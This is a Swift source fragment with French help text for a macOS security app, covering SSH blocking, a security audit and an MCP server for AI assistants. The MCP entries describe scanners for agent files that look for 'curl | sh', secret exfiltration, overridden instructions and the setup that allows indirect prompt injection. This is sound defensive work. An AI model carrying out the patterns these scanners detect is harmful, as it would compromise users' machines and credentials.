                • Blocage : une règle pf ne rejette que les nouvelles connexions (SYN) vers les ports SSH (22 et tout Port de sshd_config). Les sessions établies ne sont pas coupées. La passerelle, le DNS et l'adresse de ce Mac ne sont jamais bloqués. Le blocage est géré à part du blocage de scan de ports, du kill switch VPN et du blocage de ports, pour qu'aucun ne casse l'autre. Il ne déclenche jamais d'isolation réseau (Air-Gap). Les blocages expirés sont levés par un balayage chaque minute ; un blocage peut donc durer jusqu'à une minute de plus.
                • Exclusions : les sources de votre liste d'exclusion (IP/CIDR), celles ayant une connexion SSH ouverte en ce moment et celles connectées par clé publique depuis moins de 30 jours ne sont jamais bloquées. Sur un Mac où tourne fail2ban, sshguard ou DenyHosts, le blocage leur est laissé et vous êtes seulement prévenu.
                • Notifications : uniquement lors d'un blocage et lorsqu'une connexion réussit depuis une source qui échouait (niveau critique ; la session n'est pas coupée), regroupées par source. Un échec isolé ne notifie jamais. Les connexions (Accepted) sont enregistrées avec la source, le compte, la méthode d'authentification et l'empreinte de la clé (200 dernières) et alimentent aussi l'indice des notifications d'altération de fichiers système. ATT&CK : T1110.
                • Ouverture : barre des menus → « Surveillance des ports et appareils » → « 🔑 Détection et blocage de la force brute SSH (Pro) ». Les limites, la liste d'exclusion et la liste des sources bloquées (avec libération) se trouvent dans « Réglages du blocage de la force brute SSH… ». Activé automatiquement à l'activation de Pro (un choix de le désactiver est conservé). MCP : `get_ssh_guard_incidents` (lecture seule).
                • Limiter les sources SSH (Pro, désactivé par défaut) : dans « Réglages du blocage de la force brute SSH… », « Limiter les sources SSH » reçoit les adresses IP ou plages autorisées (IPv4 et IPv6, CIDR possible, jusqu'à 64 lignes). Activé, pf refuse les nouvelles connexions (SYN) vers les ports SSH venant d'une source absente de la liste. Les sessions déjà ouvertes ne sont pas coupées. Ce Mac lui-même et la boucle locale sont autorisés sans être listés. L'assistant privilégié refuse l'activation si la liste est vide ou si une connexion ouverte en ce moment n'y figure pas (la vérification de l'app n'est pas crue sur parole). Si la règle ne se charge pas dans pf, elle n'est pas affichée comme active. Les connexions passant par un VPN (comme Tailscale) sont jugées sur leur adresse source : ajoutez la plage nécessaire (100.64.0.0/10 pour Tailscale). L'état revient après un redémarrage de l'assistant et du Mac, et un Port ajouté à sshd_config est pris en compte en moins d'une minute. Aucune règle pass n'est ajoutée : elle ne traverse donc pas un kill-switch VPN. C'est une règle distincte des blocages de force brute, sans effet mutuel. Si Pro prend fin, elle n'est pas retirée automatiquement ; vous pouvez toujours la lever vous-même avec « Lever la limite ».
                """,
                recommendation: "Si votre propre adresse change en déplacement, connectez-vous d'abord une fois par clé publique ou inscrivez la plage dans la liste d'exclusion pour ne pas être bloqué par erreur. Si vous êtes bloqué, libérez la source depuis la liste de la fenêtre de réglages. Abandonner l'authentification par mot de passe au profit de la seule clé publique rend la force brute inutile."
            ),
            LocalizedEntry(
                id: "feat_sensor_pairing",
                title: "Appairage RoamSwitch Sensor (code d'appairage, Pro)",
                summary: "Gère l'appairage de confiance mutuelle avec un produit distinct, « RoamSwitch Sensor » (un concentrateur d'audit actif dédié), sur le même réseau local. Utilise un flux d'appairage actif via un code émis par le Sensor — aucune découverte automatique par mDNS, le Sensor étant supposé fonctionner avec une IP fixe. Pro uniquement.",
                details: """
                • Fonctionnement : génère et conserve de façon persistante sa propre paire de clés Ed25519. Pour s'appairer, cet appareil se connecte à l'écouteur TCP du Sensor (port 50543) avec un code d'appairage à usage unique émis par l'opérateur du Sensor (expire 10 minutes après émission), ainsi que l'adresse/le nom d'hôte de cet appareil. Si le code est valide, le Sensor ajoute la clé publique de cet appareil à sa liste de confiance.
                • Demander un audit : une fois appairé, « Demander un audit au Sensor » demande au Sensor d'exécuter un audit actif (vérification d'accessibilité). Le Sensor générant les résultats de façon asynchrone, l'assistant privilégié toujours actif de cet appareil interroge le résultat toutes les 5 minutes, jusqu'à 5 fois. Les résultats récupérés sont également enregistrés sur cet appareil et affichés sous « Résultats d'audit » dans l'écran des réglages.
                • Pour l'ouvrir : barre de menus → « Surveillance des ports et appareils » → « 🔍 Appairage RoamSwitch Sensor… ». Affiche la clé publique/l'adresse de cet appareil (avec un bouton de copie), les Sensors appairés (avec un bouton Désappairer), un formulaire de saisie du code d'appairage et la liste des résultats d'audit.
                • Utilise le même protocole de contrôle TCP que l'édition Linux (`roamswitch-core::sensor_pairing`) — port 50543, JSON délimité par des retours à la ligne, signatures Ed25519.
                • Protection du transport (TLS) : l’API de contrôle est jointe en TLS 1.3 et le certificat du Sensor n’est approuvé que par épinglage de son empreinte (SHA-256 du certificat ; ni autorité de certification ni nom d’hôte vérifiés). Lors de l’appairage, vous saisissez à la main l’empreinte affichée sur l’écran du Sensor (elle n’est jamais récupérée via le réseau). La demande d’appairage est liée par signature à cette empreinte et à la clé de cet appareil : un homme du milieu présentant un autre certificat échoue. Si le Sensor régénère son certificat (tls rotate), les connexions sont refusées ; réépinglez avec « Enregistrer / mettre à jour l’empreinte » en saisissant la nouvelle valeur affichée sur le Sensor (jamais automatique). Un Sensor appairé avant l’épinglage continue en texte clair (avertissement affiché) ; en cas d’échec TLS, il n’y a aucun repli automatique vers le texte clair.
                """,
                recommendation: "N'utilisez qu'un code d'appairage réellement émis depuis l'écran opérateur d'un Sensor que vous avez vous-même installé. Si l'on vous demande de saisir un code inconnu, n'appairez pas — renseignez-vous plutôt auprès de l'administrateur du réseau."
            ),
            LocalizedEntry(
                id: "feat_security_health_checker",
                title: "Audit de sécurité Mac (score et étapes de correction)",
                summary: "Vérifie le Mac dans des domaines comme le renforcement système, la défense réseau, l'authentification et le contrôle d'accès, l'exposition des ports, la protection contre les malwares et la défense physique des appareils, et affiche un score de 0 à 100, une note, ainsi que les étapes pour corriger chaque point non validé. Disponible dans l'édition gratuite.",
                details: """
                • Renforcement système : 1. FileVault, 2. SIP (Protection de l'intégrité du système), 3. Gatekeeper, 4. mises à jour de sécurité automatiques, 5. Apple XProtect, 6. sauvegarde (la dernière sauvegarde Time Machine date de 7 jours au plus ; la restauration n'est pas testée).
                • Défense réseau : 7. pare-feu macOS, 8. mode furtif, 9. force du chiffrement Wi-Fi, 10. surveillance de l'usurpation ARP, 11. verrouillage ARP de la passerelle, 12. détection automatique du proxy (WPAD / PAC).
                • Authentification et contrôle d'accès : 13. configuration de la connexion SSH distante (connexion root désactivée, authentification par clé uniquement), 14. élévation de privilège sudo (audit `NOPASSWD`), 15. fichiers d'identifiants des agents IA.
                • Services et exposition des ports : 16. ports exposés.
                • Protection contre les malwares et les téléchargements : 17. Protection Web et E-mail, 18. Protection DNS contre les menaces, 19. protection contre l'hameçonnage et les liens malveillants (avertissement de site frauduleux de Safari).
                • Ports physiques et appareils : 20. Protection physique du port contre USB non autorisé / BadUSB, 21. protection de connexion d'accessoire macOS.
                • Non applicable : le pare-feu et le mode furtif sur un réseau fiable, le SSH lorsque la connexion distante est désactivée, et l'audit sudo avant la connexion de l'assistant sont exclus du score.
                • 22. Certificats de confiance ajoutés (autorités de certification) (`trust_anchors`, défense réseau) : lit `security dump-trust-settings` pour le domaine utilisateur et le domaine administrateur. Un certificat n'y a des réglages de confiance que si une personne, un administrateur ou un profil en a défini ; les certificats listés sont donc ceux que quelqu'un a ajoutés. Les certificats racines d'Apple ne sont pas comptés, ni un certificat dont le résultat de confiance est « deny » (défiance). Si le nom d'un certificat ajouté ressemble à un outil d'interception (mitm, proxy, charles, fiddler, burp, portswigger, zscaler, netskope, squid, inspection, sslsplit), la vérification échoue et le nomme (3 noms au plus). Tout autre certificat ajouté (une racine d'entreprise, mkcert) est affiché à titre d'information et la vérification est réussie (sans problème si vous l'avez configuré vous-même). Si la commande ne peut pas être lue, le résultat est « n'a pas pu être vérifié ». Pourquoi : un proxy qui lit le trafic chiffré, mots de passe et clés d'API compris, a besoin que le Mac fasse confiance à son autorité de certification. Ce qu'il ne voit pas : un certificat qu'une application embarque pour elle-même, et le moment où un certificat a été ajouté ; un nouveau n'est pas notifié lorsqu'il apparaît. Couverture de détection : T1553.004 (partielle). Il ne modifie rien et n'envoie rien.
                • 23. Vulnérabilités probablement exploitées (logiciels installés) (`package_cve_exposure`, renforcement système) : vérifie les paquets Homebrew et PHP. Les paquets Homebrew lus avec `brew list --versions` sont comparés aux données signées de CVE connues (pour Homebrew) que fournit le programme de mise à jour et à la liste KEV de la CISA reçue chaque jour. L'élément échoue si une vulnérabilité confirmée comme exploitée par la CISA (KEV), ou dont l'EPSS atteint 90 % ou plus, subsiste dans une version concernée ; il indique le nom du paquet et le numéro de CVE (jusqu'à 3 dans la ligne d'état). Les constats couverts par une acceptation de risque non expirée ne comptent pas. Pour PHP, il lit la version des exécutables de Homebrew, MAMP, Herd et PATH, ainsi que les réglages de php.ini, FPM et Apache. PHP échoue pour une version antérieure au correctif (les deux vulnérabilités critiques CVE-2026-109618 et CVE-2026-109619 ; corrigées dans 8.2.35, 8.3.36, 8.4.27 et 8.5.12 ; 8.1 et antérieures n'ont pas de correctif) ou pour les conditions de CVE-2026-115560 (un réglage php_binary ou php_serialize, un code d'application qui le change avec ini_set(), et upload_progress activé, tout à la fois ; pas encore de correctif). Les constats de gravité moyenne ou inférieure, comme mod_php ou upload_progress activé, ne le font pas échouer. Un php de Homebrew que les données listent est compté d'après les données, pas deux fois. Les exécutables PHP ne sont lancés que pour afficher leur version. Aucune connexion réseau. Le résultat est conservé 30 minutes ; si la vérification ne se termine pas en 20 secondes, l'élément indique « Impossible de vérifier ». Sans paquet Homebrew et sans PHP, l'élément est non applicable et n'entre pas dans le score. Sans données, il indique aussi « Impossible de vérifier ». Ne sont pas visibles les logiciels autres que PHP non installés avec Homebrew, les vulnérabilités sans ligne dans les données et les CVE entrées dans la liste KEV après la dernière liste KEV reçue (la ligne de détail indique la version des données et la date KEV). Les fichiers de session PHP sont lus par l'analyse de détection des web shells, pas par cet élément. La ligne d'état indique combien de paquets installés figurent dans les données.
                • 24. Exposition via Tailscale (`overlay_exposure`, défense réseau) : vérifie ce que le tailnet peut voir de ce Mac lorsqu'il fait partie d'un tailnet. Quand le blocage des connexions entrantes de Tailscale (shields up) est désactivé, le contrôle échoue si un port à risque (SSH, partage de fichiers, accès à distance, une base de données, un serveur d'inférence IA sans authentification, etc.) écoute là où le tailnet peut l'atteindre. Seuls comptent les écoutes liées à un joker ou à une adresse du tailnet (100.64.0.0/10, fd7a:115c:a1e0::/48) ; une écoute uniquement sur l'adresse du réseau local ou sur la boucle locale ne compte pas. Il échoue aussi lorsque ngrok ou cloudflared fonctionne à côté de Tailscale (jugé d'après le nom du fichier exécutable). L'annonce d'un nœud de sortie ou de routes de sous-réseau, et Tailscale SSH, sont affichés comme état et ne font jamais échouer le contrôle. Sont lus : `tailscale status --json` (seulement s'il fonctionne), `tailscale debug prefs` (seulement ShieldsUp, AdvertiseRoutes et RunSSH ; le reste est écarté et aucune clé n'est enregistrée), la liste des ports en écoute et les noms des programmes en cours. Rien n'est envoyé à l'extérieur et aucun réglage n'est modifié. Si Tailscale est introuvable ou à l'arrêt, le point ne s'applique pas et ne compte pas dans le score. Quand un port à risque est accessible et que le blocage entrant est désactivé, le contrôle lit aussi `tailscale debug netmap` (seulement le PacketFilter, les règles ACL reçues par cet appareil, et le nombre de pairs, les appareils que ce Mac voit, qui sont seulement comptés sans que leur contenu soit lu ; les clés de cette sortie sont écartées et rien n'est enregistré). Un port que ces règles limitent à des appareils précis s'affiche comme "N sources" et n'est pas signalé ; un port qu'aucune règle n'autorise n'est pas signalé non plus. Mais quand le nombre de sources atteint presque tous les appareils que ce Mac voit (au moins 5 appareils, 90 % ou plus), le port est considéré comme non restreint, il est signalé et s'affiche comme « joignable depuis presque tout le tailnet ». Cela ne signifie jamais que l'ACL est correcte. Si les règles ne peuvent pas être lues avec certitude (commande non autorisée ou en échec, sortie qui n'est pas le JSON attendu, règle avec joker, plage ou capacités), le verdict reste celui obtenu sans ACL et le port est toujours signalé. Le pare-feu de macOS n'est pas accepté comme raison de réussir. Pour bloquer les connexions entrantes, exécutez `sudo tailscale set --shields-up` (les connexions de ce Mac vers les autres appareils continuent de fonctionner).
                • 25. Exposition SNMP (`snmp_exposure`, exposition des ports) : lit la configuration du service SNMP (snmpd) fourni avec macOS. Dans /etc/snmp/snmpd.conf et les fichiers *.conf de snmpd.conf.d et snmpd.d, échec si une ligne garde le nom de communauté SNMP par défaut sans limiter ni la source ni l'OID (rocommunity, rwcommunity, ou un com2sec dont la source est default). Si snmpd écoute (UDP 161 sur une adresse autre que la boucle locale), l'alerte signale que d'autres appareils peuvent dès maintenant y lire des informations ; s'il est arrêté, que ce serait le cas dès son activation. La configuration d'origine réussit, car elle est limitée à un seul OID, et snmpd est livré désactivé. Un service qui écoute avec une configuration saine (SNMPv3 seul, par exemple) n'est pas un échec. Seuls les fichiers de configuration et la sortie de `netstat -an -p udp` sont lus ; snmpd n'est pas démarré et rien n'est envoyé au réseau. Les noms de communauté ne sont ni affichés ni journalisés. Les lignes include de snmpd.conf ne sont pas suivies.
                • 26. Identification des réseaux de confiance (liaison consignée) (`trusted_network_identity`, défense réseau) : vérifie si le réseau enregistré auquel le Mac est connecté a été enregistré avec le type de liaison (Open, WPA2, etc.). Un ancien enregistrement sans cette information est approuvé d'après la seule MAC de la passerelle : un faux réseau reprenant la même MAC avec un chiffrement plus faible passerait inaperçu, d'où l'échec. Sans connexion à un réseau enregistré, la vérification est sans objet et n'entre pas dans le score. Choisissez « Réenregistrer sur le réseau actuel pour consigner la liaison » sous « Réseaux enregistrés » dans le menu pour corriger (le nom et le niveau de protection ne changent pas). Seuls la liste des enregistrements sur l'appareil et la MAC de la passerelle déjà connue sont lues ; rien n'est envoyé au réseau.
                • 27. Données Alpine pour l'analyse des images de conteneur (`container_image_map`, renforcement système) : vérifie si les données Alpine signées, auxquelles l'outil MCP `run_container_image_scan` compare une image Alpine, sont installées. L'app les installe une fois par semaine. Tant qu'elles ne le sont pas, une image Alpine reçoit « non vérifié » (`no_map`), ce qui ne doit pas être lu comme « rien trouvé ». Le point est sans objet, et exclu du score, quand docker n'est pas installé. Un seul fichier local est lu, rien n'est envoyé sur le réseau et aucune analyse d'image n'est lancée.
                • Notes : 100 = S, 85-99 = A, 70-84 = B, en dessous de 70 = C. Aussi disponible via l'outil MCP `get_security_report`.
                • Score et préréglages : le score est calculé par rapport au préréglage « Sécurité maximale », pris comme idéal. Une protection que les préréglages activent ou désactivent compte comme réussie quand elle est activée et comme échouée quand elle est désactivée. Une protection déjà vérifiée par un point existant n'est pas comptée deux fois. Les protections qui exigent Pro, ou dont les prérequis ne sont pas remplis, sont sans objet. Le point « Écart avec le préréglage » (`preset_gap`) n'entre pas dans le score ; il liste l'écart entre le préréglage choisi et « Sécurité maximale ». Un score plus bas avec un préréglage plus léger est le comportement normal.
                • État des protections : une fenêtre qui indique, protection par protection (36), si chaque protection activée fonctionne réellement. On l’ouvre depuis le menu (Diagnostic de sécurité du Mac > 🛡️ État des protections…) ou avec « Afficher toutes les protections… » sur la carte placée en tête du rapport de diagnostic (un résumé et seulement les protections qui ne fonctionnent pas). Il y a cinq états : Active, Partiellement active, Inactive, Désactivé et Pro uniquement. Une protection qui ne fonctionne pas affiche son code de raison (par exemple `pro_not_active`, `helper_not_connected`, `system_extension_not_approved`) et une phrase sur la cause et la solution ; selon la raison, un bouton s’affiche aussi : « Activer Pro… », « Approuver l’assistant… » ou « Ouvrir les Réglages Système… ». L’affichage se relit toutes les 15 secondes et avec « Vérifier à nouveau ». Une fonction Pro seulement activée par défaut sur un Mac sans Pro s’affiche « Pro uniquement » et ne compte pas comme une panne. Tant qu’une protection ne fonctionne pas, le haut du menu affiche aussi une ligne « ⚠️ Certaines protections ne fonctionnent pas (N). Voir pourquoi… ». Le verdict vient des mêmes données que les repères du menu, les notifications et l’outil MCP `get_guard_status`. Quand la mise à jour des données de détection s’est arrêtée (`state_stale`), il n’y a pas de notification ; elle n’apparaît que dans le menu et dans cette fenêtre. Chaque ligne indique ce que la protection surveille (son rôle) et où elle se trouve dans le menu. Une ligne qui ne fonctionne pas montre aussi la cause, la conséquence pour la détection, la situation (quelle entrée s'est arrêtée, nombre et heure des redémarrages, noms des fichiers illisibles et raison), des étapes numérotées et les boutons disponibles (ouvrir les réglages d'Accès complet au disque, redémarrer cette protection, ouvrir cette fonction, etc.). L'infobulle du menu et la notification commencent par les mêmes phrases (nom, rôle, entrée, cause, conséquence). Les readers de `get_guard_status` contiennent des exemples de ce que la dernière analyse n'a pas pu lire (skippedSamples : chemin et raison, 5 au maximum).
                • Notification de réglage affaibli (activée par défaut) : après un diagnostic, un réglage conforme la fois précédente (ou sans objet) et non conforme maintenant est signalé en une seule notification. Elle couvre 10 réglages qui ne changent pas d'eux-mêmes (SSH, sudo, SIP, Gatekeeper, mises à jour automatiques, XProtect, protection anti-hameçonnage du navigateur, protection de la connexion des accessoires, FileVault, ancienneté de la sauvegarde). Ce qui dépend de l'instant (Wi-Fi, ARP, ports exposés) est écarté, de même que les éléments du pare-feu, dont le résultat dépend du réseau connecté. Un contrôle qui n'a pas pu être mesuré n'est pas compté. Le premier diagnostic ne fait qu'enregistrer, le même point n'est pas répété dans les 24 heures, et un affaiblissement survenu pendant que la notification était désactivée n'est pas signalé à sa réactivation. Rien n'est envoyé. Désactivez-la avec « Notifier si un réglage est affaibli » dans le menu ; son état est configRegressionNotice dans `get_guard_status`. L'édition Linux a la même fonction (le démon s'en charge après son audit horaire, sans distinction Pro).
                • Notifications indiquant que la protection s'est arrêtée ou affaiblie (un garde arrêté, l'assistant ou l'extension Endpoint Security arrêtés, l'état de la protection illisible, un interrupteur de service de partage en échec, un nœud de sortie Tailscale hors ligne ou dont la route n'est pas protégée) : envoyées à Free comme à Pro (bannière et historique des notifications). Le même texte n'est pas répété en moins de 10 minutes, et une fenêtre de maintenance les fait taire, comme pour Pro. Les notifications de détection ne changent pas.
                • Audit des autorisations des extensions de navigateur (élément de menu « 🧩 Contrôler les permissions des extensions de navigateur… ») : lit le manifest.json des extensions des navigateurs de la famille Chromium et les classe selon la combinaison des autorisations. debugger est élevé ; l'accès à tous les sites avec webRequest, cookies, tabs ou scripting est moyen ; nativeMessaging, proxy, management et une autorisation forte seulement demandée plus tard sont informatifs. Une extension chargée en mode développeur, ou mise à jour depuis un autre endroit qu'un store, reçoit une note au lieu d'un niveau. Par rapport à l'état que vous avez marqué comme vérifié, une nouvelle extension ou une autorisation élargie est signalée automatiquement (la notification est Pro ; simple notification, rien n'est arrêté). Rien n'est envoyé sur le réseau et la liste reste sur ce Mac. Firefox n'est pas lu.
                """,
                recommendation: "Ouvrez régulièrement le rapport d'audit, traitez les points marqués ⚠️ en suivant les étapes de correction, et maintenez au moins la note A."
            ),
            LocalizedEntry(
                id: "feat_autonomous_sentinel",
                title: "Patrouille autonome en arrière-plan, mises à jour des définitions ClamAV & analyses planifiées",
                summary: "Toutes les 4 heures, rafraîchit en arrière-plan l'audit de sécurité, les ports, les appareils USB et l'état de XProtect (toutes éditions). Pro avertit en outre en cas de baisse de score, met à jour automatiquement les définitions ClamAV, et exécute une analyse antivirus quotidienne.",
                details: """
                • Audit périodique (toutes éditions) : environ 30 secondes après le lancement puis toutes les 4 heures, afin que les résultats restent à jour même si vous restez sur un même réseau pendant des heures.
                • Avertissement de baisse de score (Pro) : notifie lorsque le score tombe sous 80 ou que 4 points ou plus échouent.
                • Définitions ClamAV (Pro) : exécute `freshclam` silencieusement.
                • Analyse planifiée (Pro) : une fois par jour, analyse `~/Downloads`, `~/Desktop` et `~/Library/LaunchAgents` avec ClamAV. Les menaces sont mises en quarantaine automatiquement avec une alerte urgente ; un résultat propre entraîne un simple avis discret de fin. Si seule la signature de test EICAR est trouvée, rien n'est affiché, seule une trace est ajoutée à l'historique des notifications.
                """,
                recommendation: "En Pro, installez ClamAV pour que les mises à jour des définitions et les analyses planifiées s'exécutent automatiquement."
            ),
            LocalizedEntry(
                id: "feat_simulation_self_test",
                title: "Outils de simulation (auto-test)",
                summary: "Testez en toute sécurité que la défense contre les rançongiciels, l'Air-Gap lié à la détection de malware et la détection des risques Docker fonctionnent, sans aucune attaque réelle ni dommage aux fichiers.",
                details: """
                • Emplacement : en bas de « Protection contre les malwares (XProtect & ClamAV) ».
                • 🚨 Simulation de défense contre les rançongiciels (Test)… : exécute les mêmes étapes qu'une tentative de chiffrement détectée pour vérifier l'Air-Gap et la fenêtre d'urgence. Aucun fichier n'est endommagé.
                • 🚨 Simulation de l'Air-Gap lié à la détection de malware (test)… : exécute les mêmes étapes qu'une vraie détection XProtect pour vérifier le confinement et la fenêtre d'urgence. L'événement est étiqueté comme simulation.
                • ⚠️ Simulation de détection des risques Docker (Test)… : vérifie que la notification de conteneur privilégié arrive. Docker n'est pas touché.
                • Remarque : les tests d'Air-Gap coupent réellement le réseau temporairement. Levez le confinement depuis la fenêtre d'urgence (les simulations comptent comme forte confiance : elles ne se lèvent pas d'elles-mêmes au bout de 10 minutes et passent en mode dégradé après 1 heure au plus).
                • Pour tester la protection des téléchargements, vous pouvez utiliser un fichier de test EICAR inoffensif (pas de bannière ; enregistré dans l'historique des notifications).
                """,
                recommendation: "Exécutez une simulation une fois après l'activation de Pro ou une modification des réglages pour confirmer que les notifications et l'Air-Gap se comportent comme prévu."
            ),
            LocalizedEntry(
                id: "feat_privileged_helper",
                title: "Outil assistant privilégié (RoamSwitchHelper, XPC)",
                summary: "Seules les opérations nécessitant les droits root (pare-feu PF, services de partage, DNS, Air-Gap, etc.) sont effectuées par un assistant LaunchDaemon à privilèges séparés, via XPC.",
                details: """
                • Séparation des privilèges : l'app principale s'exécute avec des droits d'utilisateur normaux et ne délègue à `RoamSwitchHelper` que les changements de règles pf, le contrôle des démons de partage, les réglages DNS, l'épinglage ARP, le hachage des fichiers critiques et tâches similaires.
                • Enregistrement : enregistré via le SMAppService de macOS en tant que LaunchDaemon intégré à l'app. La première utilisation nécessite une approbation sous Réglages Système → Général → Éléments de connexion et extensions. Il ne peut pas être enregistré si l'app n'est pas dans le dossier Applications (faq_install_location).
                • Démons associés : des LaunchDaemons assistants pour le filet de sécurité de l'Air-Gap (libération automatique après 10 minutes en faible confiance, mode dégradé après le plafond en forte confiance) et la porte de démarrage (jusqu'à 90 secondes) sont également enregistrés.
                • Vérification : les signatures de code (Team ID) sont vérifiées lors des connexions XPC, rejetant les appels de processus non autorisés.
                • Nouvelle approbation après une mise à jour : l'app tente automatiquement de basculer vers le nouvel assistant, mais macOS peut tout de même le laisser en attente d'approbation. Dans ce cas, l'icône de la barre de menus passe en avertissement et affiche « ⚠️ Nouvelle approbation requise après la mise à jour », avec en plus une notification.
                • Enregistrement des fichiers d'état : les fichiers d'état que l'assistant et l'app enregistrent sont écrits dans un fichier temporaire du même dossier, vidés sur disque, puis renommés à leur place. Une destination qui est un lien symbolique n'est pas écrite. Un fichier que plusieurs processus mettent à jour, comme l'app et le serveur MCP, est verrouillé avant d'être lu et écrit. Un JSON où une clé apparaît deux fois est traité comme endommagé, jamais comme un enregistrement vide.
                """,
                recommendation: "Approuvez l'assistant lorsque vous y êtes invité au premier lancement. S'il n'est pas approuvé, le menu affiche « ⚠️ Approuver l'assistant… ». Si cet avertissement ou cette notification apparaît après une mise à jour, les mêmes étapes (Réglages Système > Général > Éléments d'ouverture et extensions) permettent de l'approuver à nouveau."
            ),
            LocalizedEntry(
                id: "feat_mcp_server",
                title: "Intégration du serveur MCP (accès pour les assistants IA)",
                summary: "RoamSwitch.app inclut un serveur MCP (Model Context Protocol), permettant à des assistants IA comme Claude de s'informer sur l'état de sécurité de votre Mac. Aucun outil ne modifie les réglages, les niveaux de protection, les ports ni les appareils. Seuls trois outils écrivent quelque chose, et uniquement dans leurs propres fichiers d'enregistrement.",
                details: """
                • Transport : stdio local uniquement. Binaire : `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`.
                • Principaux outils (43 au total) : `get_security_report` (audit de sécurité), `verify_security_findings` (revérifie si les constats de l'audit sont toujours présents ; lecture seule ; `change` distingue une correction d'un contrôle qui ne s'appliquait pas), `get_exposed_ports`, `get_guard_status`, `audit_url_safety`, `audit_secrets`, `audit_mcp_configs` (vérifie les fichiers de configuration des clients MCP à la recherche d'entrées risquées, y compris un serveur qui lit des textes écrits par d'autres à côté d'un serveur qui peut exécuter des commandes ou envoyer des données vers l'extérieur (la configuration dont l'injection de prompt indirecte a besoin) ; local, lecture seule ; s'ouvre aussi dans une fenêtre dédiée via Protection contre les malwares → « 🧩 Auditer la config MCP (intégrations IA)… »), `audit_agent_setup` (vérifie les fichiers d'instructions, les skills et les réglages OpenClaw donnés aux agents IA à la recherche de contenu risqué, comme des caractères Unicode invisibles, des instructions écrasées, curl | sh et la forme d'une exfiltration de secrets ; vérifie aussi la mémoire des agents avec les mêmes règles et, dans les projets enregistrés, `.vscode/tasks.json` (tâches exécutées à l'ouverture du dossier) et `.github/workflows` (code de pull request exécuté avec des secrets, texte non fiable inséré dans des scripts, actions tierces non épinglées à un commit) ; dans les réglages de Claude Code (`settings.json` et `settings.local.json` dans `~/.claude` et dans le dossier `.claude` de chaque projet enregistré), vérifie aussi un mode d'autorisation qui exécute tout sans demander, une règle d'autorisation qui admet n'importe quelle commande, des hooks et un point d'accès d'API modifié, et signale les réglages devenus plus permissifs depuis que l'état a été marqué comme vérifié (une règle de refus supprimée, une règle d'autorisation large ou un hook ajoutés, le mode d'autorisation relevé, le bac à sable désactivé) ; le texte des règles et des commandes n'est jamais renvoyé ; local, en lecture seule ; s'ouvre aussi dans une fenêtre depuis Protection anti-malware → « 🤖 Auditer les fichiers d’instructions des agents IA… »), `audit_security_logs`, `get_quarantine_status`, `get_notification_history`, `get_canary_status`, `get_port_anomaly_incidents`, `get_ssh_guard_incidents` (enregistrements de force brute SSH et connexions SSH récentes ; lecture seule), `get_runtime_threat_status`, `get_incident_timeline` (chronologie des incidents de confinement),`run_container_image_scan`(compare les paquets d'une image Alpine, Debian ou Ubuntu locale, lue avec docker save, à la carte des CVE de sa propre distribution et de sa propre version ; les autres distributions et versions sont signalées comme non couvertes ; rien n'est exécuté dans l'image ; lecture seule),`run_container_version_check`(vérifie la version amont de chaque conteneur en cours d'exécution, NGINX_VERSION pour nginx, par rapport aux avis publiés par le projet ; seule la sortie de docker est lue, les autres variables d'environnement sont écartées ; lecture seule),`get_detection_coverage` (liste les techniques d'attaque que RoamSwitch peut ou ne peut pas détecter ; lecture seule), `get_network_history` (apprentissage de l'historique réseau), `get_system_timeline` (relevé quotidien des ports en écoute, des paquets Homebrew et des empreintes des principaux fichiers de configuration, avec ce qui a changé ; lecture seule), `get_privilege_escalation_paths` (exécute le PathScope installé avec vos droits et renvoie comment un compte pourrait atteindre root ; lecture seule), `get_access_log_report` (exécute l'AccessScope installé avec vos droits et renvoie les attaques trouvées dans les journaux web, SSH et d'authentification lisibles ; lecture seule), `get_link_guard_status` (mode de Link Guard, où il s'applique, listes d'autorisation et de blocage supplémentaires et blocages des 7 derniers jours ; lecture seule), `get_vpn_status` (les réglages du VPN sur les réseaux non fiables ; l'état réel du tunnel n'est pas visible ici), `verify_fim` (recalcule l'empreinte des fichiers système critiques lisibles et la compare à la référence enregistrée ; lecture seule), `run_package_cve_scan`, `run_package_cve_scan_languages`, `run_active_vuln_scan` (sondes non destructives vers 127.0.0.1 uniquement), `run_npm_audit_signatures` (contacte le registre npm ; Pro, sur option), et `get_app_help` (cette base de connaissances).
                • Journal d'exécution des processus (Pro, lecture seule) : `search_exec_events` (rechercher les événements de lancement) et `get_process_tree` (ancêtres et descendants d'un processus).
                • Ressources : 4 documents (`roamswitch://docs/features`, `roamswitch://docs/alerts-and-messages`, `roamswitch://docs/settings-guide`, `roamswitch://docs/troubleshooting`), 5 compétences (`roamswitch://skills/<nom>` : procédures pas à pas pour qu'un agent IA juge les alertes d'anomalie de port, les résultats du scan actif et des CVE de paquets, le rançongiciel et la chronologie des incidents, et clôture les constats) et 31 fiches de menace (`roamswitch://threat-briefs/<acteur>` : références sur des acteurs étatiques, avec les fonctions RoamSwitch correspondantes). 40 ressources au total.
                • Autres outils en lecture seule : `get_ransomware_entropy_guard_status` (alertes de chiffrement de masse fondées sur l'entropie, programmes et dossiers que vous avez exclus de cette protection), `get_browser_credential_watch_status` (lectures des stockages de mots de passe et de cookies des navigateurs par d'autres programmes, et notifications que vous avez arrêtées), `get_sensor_audit_results` (résultats d'audits récupérés auprès d'un RoamSwitch Sensor appairé ; il ne demande jamais d'audit), `get_vulnerability_scan_history` (quand chaque sonde du scan actif a tourné pour la dernière fois, sur quel port, et le résultat).
                • Vérifications réseau d'audit_url_safety : par défaut, `audit_url_safety` analyse uniquement sur ce Mac et n'envoie rien (`networkChecks` vaut `disabled`). Lorsque vous activez « Laisser aussi les outils d'IA (MCP audit_url_safety) vérifier les cibles de redirection et le DNS d'une adresse e-mail » dans la fenêtre de vérification de lien (Protection antimalware → « 🔗 Vérifier un lien manuellement… » ; désactivé par défaut), il fait pour le lien transmis par une IA ce que fait cette fenêtre : requêtes HEAD le long des redirections (5 sauts au plus, 3 secondes pour se connecter et 3 pour transférer, sans corps de page, sans cookies ni Referer, sans proxy), date de début du certificat TLS, et requêtes MX, SPF et DMARC pour une adresse e-mail. Il ne se connecte jamais à des adresses de bouclage, privées, link-local, CGNAT, unique-local ou de métadonnées cloud (une redirection vers l'une d'elles arrête le suivi et `redirectBlockedReason` en donne la raison), et il autorise 10 vérifications par minute, des URL de 2048 caractères au plus et 30 secondes par appel. Comme l'IA choisit l'adresse, l'URL elle-même peut atteindre l'hôte qu'elle désigne : ne l'activez que si vous l'acceptez.
